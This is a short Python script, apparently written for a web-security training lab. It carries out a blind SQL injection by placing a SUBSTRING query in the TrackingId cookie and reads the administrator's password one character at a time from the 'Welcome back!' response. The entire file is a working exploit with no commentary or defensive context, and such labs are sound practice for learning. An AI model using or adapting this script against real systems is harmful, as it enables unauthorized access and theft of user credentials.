import requests
import sys

if len(sys.argv) <3 :
	sys.exit("usage: python3 blind.py <trackingId> <url>")


cookie = sys.argv[1]
password = []

s=requests.Session()
url = sys.argv[2]

pos=1
print("Finding password...")
while len(password) == pos-1:
	for c in "abcdefghijklmnopqrstuvwxyz0123456789":
		value = f"{cookie}' AND SUBSTRING((SELECT password FROM users WHERE username = 'administrator'),{pos}, 1) = '{c}'--"
		r= s.get(url, cookies={"TrackingId":value})
		if "Welcome back!" in r.text:
			password.append(c)
			print(pos,c)
			break
	pos =pos+1

print(f"password = {''.join(password)}")

